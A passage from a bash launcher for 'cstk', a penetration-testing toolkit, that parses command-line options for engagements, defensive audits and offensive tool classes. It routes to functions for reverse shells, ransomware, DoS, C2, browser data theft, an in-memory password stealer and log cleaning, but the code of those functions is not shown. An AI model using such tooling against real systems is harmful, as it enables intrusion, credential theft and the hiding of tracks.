    (( tour_rc == 0 )) && mark_tour_complete
    exit "$tour_rc"
fi

if [[ "$1" == "--use" ]]; then
    [[ $# -ge 2 ]] || { echo "--use requires an engagement ID" >&2; exit 2; }
    apply_engagement_selection "$2" || exit 1
    shift 2
fi
if [[ "${1:-}" == --engagement-template || "${1:-}" == --engagement-resume ]]; then
    [[ $# -eq 1 ]] || { echo "This option takes no arguments." >&2; exit 2; }
    case "$1" in
        --engagement-template) run_engagement_helper form-template ;;
        --engagement-resume) run_engagement_helper resume ;;
    esac
    exit $?
fi
if [[ "${1:-}" == --engagement-import ]]; then
    [[ $# -eq 2 ]] || { echo "Usage: cstk --engagement-import /absolute/path/to/form.json" >&2; exit 2; }
    run_engagement_helper create --config "$2"
    exit $?
fi
if [[ "${1:-}" == --report ]]; then
    [[ $# -eq 2 ]] || { echo "Usage: cstk --report ENGAGEMENT_ID" >&2; exit 2; }
    open_engagement_reporting "$2"
    exit $?
fi
if [[ $# -eq 1 && "$1" =~ ^(-G|--engagements)$ ]]; then
    engagement_manager_menu
    exit $?
fi
if [[ $# -eq 0 ]]; then
    [[ -t 0 && -t 1 ]] || { echo "The CSTK menu requires an interactive terminal." >&2; exit 2; }
    check_updates_on_startup
    check_if_password_is_needed
fi
if [[ $# -eq 1 && "$1" =~ ^(-T|--tty)$ ]]; then
    show_tty_upgrade_guide
    exit $?
fi
if [[ $# -eq 1 && "$1" =~ ^(-C|--check-updates)$ ]]; then
    run_update_manager check
    exit $?
fi
if [[ $# -eq 1 && "$1" =~ ^(-U|--update)$ ]]; then
    run_update_manager update
    exit $?
fi
if [[ "${1:-}" == "--auto-update" ]]; then
    [[ $# -ge 2 && $# -le 3 ]] || { echo "Usage: cstk --auto-update {on [HH:MM]|off|status}" >&2; exit 2; }
    set_auto_updates "$2" "${3:-}"
    exit $?
fi
if [[ $# -eq 1 && "$1" == --private-data ]]; then
    private_data_menu
    exit $?
fi
if [[ $# -ge 2 && "$1" == "--control" ]]; then
    shift
    run_control_client "$@"
    exit $?
fi
# DEFENSE accepts a target argument; keep legacy class dispatch below unchanged.
if [[ ${1:-} == -D || ${1:-} == --defense || ${1:-} == -D* ]]; then
    defense_option=$1
    shift
    case "$defense_option" in
        -D|--defense)
            if [[ $# == 0 ]]; then
                if [[ -t 0 ]]; then defense_menu; else grep '^#//D' <"${BASH_SOURCE[0]}" | cut -c 5-; fi
                exit $?
            fi
            defense_tool=$1; shift ;;
        -Dl) defense_tool=--linux-audit ;;
        -Dw) defense_tool=--web-tls ;;
        -Dp) defense_tool=--project ;;
        -Dc) defense_tool=--web-check ;;
        *) echo "Invalid DEFENSE option." >&2; exit 2 ;;
    esac
    case "$defense_tool" in
        l|-l|--linux-audit)
            [[ $# == 0 ]] || { echo "Linux audit takes no launcher arguments." >&2; exit 2; }
            linux_security_assessment; exit $? ;;
        w|-w|--web-tls)
            [[ $# == 1 ]] || { echo "Usage: cstk -Dw HTTP_OR_HTTPS_URL" >&2; exit 2; }
            web_tls_assessment "$1"; exit $? ;;
        --project|p|-p)
            [[ $# == 1 ]] || { echo 'Usage: cstk -Dp PROJECT_DIRECTORY' >&2; exit 2; }
            project_security_assessment "$1"; exit $? ;;
        --web-check|c|-c)
            [[ $# -le 1 ]] || { echo 'Usage: cstk -Dc [start|stop|status]' >&2; exit 2; }
            if [[ "${1:-start}" == start ]]; then
                if [[ -z "${CSTK_ENGAGEMENT_ID:-}" && -t 0 ]]; then select_standalone_lab || exit 1; fi
                engagement_dispatch_guard web_check || exit 1
            fi
            "$bin/cstk_containers" web-check "${1:-start}"; exit $? ;;
        *) echo "Unknown DEFENSE tool." >&2; exit 2 ;;
    esac
fi
if [[ $# -eq 1 && "$1" =~ ^-[OPXE].* ]]; then
    opt="-${1:1:1}"
    if [[ ${#1} -gt 2 ]]; then
        tool="-${1:2}" # "-p" from "-Op"
    else
        tool=""
        case $opt in
            -O) grep '^#//O' <"${BASH_SOURCE[0]}" | cut -c 5- ;;
            -P) grep '^#//P' <"${BASH_SOURCE[0]}" | cut -c 5- ;;
            -X) grep '^#//X' <"${BASH_SOURCE[0]}" | cut -c 5- ;;
            -E) grep '^#//E' <"${BASH_SOURCE[0]}" | cut -c 5- ;;
            *) grep '^#/' <"${BASH_SOURCE[0]}" | cut -c 5- ;;
        esac
        exit
    fi
elif [[ "$1" =~ ^--(osint|payload|postx|etc)$ ]]; then
    if [[ $# -eq 1 ]]; then
        case $1 in
        --osint)
            grep '^#//O' <"${BASH_SOURCE[0]}" | cut -c 5-
            exit
            ;;
        --payload)
            grep '^#//P' <"${BASH_SOURCE[0]}" | cut -c 5-
            exit
            ;;
        --postx)
            grep '^#//X' <"${BASH_SOURCE[0]}" | cut -c 5-
            exit
            ;;
        --etc)
            grep '^#//E' <"${BASH_SOURCE[0]}" | cut -c 5-
            exit
            ;;
        *)
            grep '^#/' <"${BASH_SOURCE[0]}" | cut -c 5-
            exit
            ;;
        esac
    elif [[ $# -ne 2 ]]; then
        grep '^#/' <"${BASH_SOURCE[0]}" | cut -c 5-
        exit 2
    fi
    opt="$1"
    tool="$2"
else
    grep '^#/' <"${BASH_SOURCE[0]}" | cut -c 5-
    exit
fi
case $opt in
    -O) class="osint1" ;;
    -P) class="payload1" ;;
    -X) class="postx1" ;;
    -E) class="etc1" ;;
    --osint) class="osint2" ;;
    --payload) class="payload2" ;;
    --postx) class="postx2" ;;
    --etc) class="etc2" ;;
    *) grep '^#/' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
esac
case $class in
    osint1)
        case $tool in
        -f) find_that_ip ;;
        -s) sweep_ip ;;
        -n) nmap_tool ;;
        -e) enum_tool ;;
        -b) breach_parse_wrapper ;;
        -g) google_dorks ;;
        -m) email_search ;;
        -p) pass_attack ;;
        -v) vuln_searcher ;;
        -u) username_gen ;;
        -h) ssh_enum ;;
        -w) waf_detect ;;
        *) grep '^#//O' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
        esac
        ;;
    osint2)
        case $tool in
        --findip) find_that_ip ;;
        --sweep) sweep_ip ;;
        --nmap) nmap_tool ;;
        --enum) enum_tool ;;
        --breached) breach_parse_wrapper ;;
        --google) google_dorks ;;
        --email) email_search ;;
        --pass) pass_attack ;;
        --vuln) vuln_searcher ;;
        --username) username_gen ;;
        --ssh) ssh_enum ;;
        --waf) waf_detect ;;
        *) grep '^#//O' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
        esac
        ;;
    payload1)
        case $tool in
        -n) netcat_choice ;;
        -v) rev_shells ;;
        -r) ransomware_shell_options ;;
        -p) rev_shells_all ;;
        -t) no_touch_script ;;
        -b) dos_bomb_attack ;;
        -s) ssh_attack ;;
        -m) msf_payloads ;;
        -a) apk_killer ;;
        -c) cnc_server ;;
        *) grep '^#//P' <"${BASH_SOURCE[0]}" | cut -c 5- && exit 2 ;;
        esac
        ;;
    payload2)
        case $tool in
        --netcat) netcat_choice ;;
        --revshell) rev_shells ;;
        --ransom) ransomware_shell_options ;;
        --revall) rev_shells_all ;;
        --notouch) no_touch_script ;;
        --bomb) dos_bomb_attack ;;
        --ssh) ssh_attack ;;
        --msf) msf_payloads ;;
        --apk) apk_killer ;;
        --cnc) cnc_server ;;
        *) grep '^#//P' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
        esac
        ;;
    postx1)
        case $tool in
        -v) check_the_vm ;;
        -b) browser_data_wrapper ;;
        -c) crypto_catch ;;
        -g) check_gtfob ;;
        -k) linux_exploits_check ;;
        -s) startup_command ;;
        -f) brute_force_file ;;
        -i) files_of_interest ;;
        -e) inmem_password_stealer ;;
        *) grep '^#//X' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
        esac
        ;;
    postx2)
        case $tool in
        --vm) check_the_vm ;;
        --browser) browser_data_wrapper ;;
        --crypto) crypto_catch ;;
        --gtfo) check_gtfob ;;
        --kernel) linux_exploits_check ;;
        --onstart) startup_command ;;
        --force) brute_force_file ;;
        --foi) files_of_interest ;;
        --inmemory) inmem_password_stealer ;;
        *) grep '^#//X' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
        esac
        ;;
    etc1)
        case $tool in
        -u) users_and_shells ;;
        -w) py_web_server ;;
        -x) extract_arch ;;
        -o) r_b_g_wrapper ;;
        -l) gpg_lookalike_wrapper ;;
        -e) create_exe_binary ;;
        -a) array_enc_script ;;
        -c) log_cleaning_tool ;;
        -h) hash_id ;;
        -z) post_x_2_go ;;
        -g) arsenal ;;
        -i) cstk_ai_analyst ;;
        *) grep '^#//E' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
        esac
        ;;
    etc2)
        case $tool in
        --users) users_and_shells ;;
        --webserver) py_web_server ;;
        --extract) extract_arch ;;
        --openssl) r_b_g_wrapper ;;
        --lookalike) gpg_lookalike_wrapper ;;
        --exe) create_exe_binary ;;
        --array) array_enc_script ;;
        --clean) log_cleaning_tool ;;
        --hashid) hash_id ;;
        --zip) post_x_2_go ;;
        --ng) arsenal ;;
        --ai) cstk_ai_analyst ;;
        *) grep '^#//E' <"${BASH_SOURCE[0]}" | cut -c 5- && exit ;;
        esac
        ;;
    *)
        grep '^#/' <"${BASH_SOURCE[0]}" | cut -c 5-
        exit
        ;;
esac
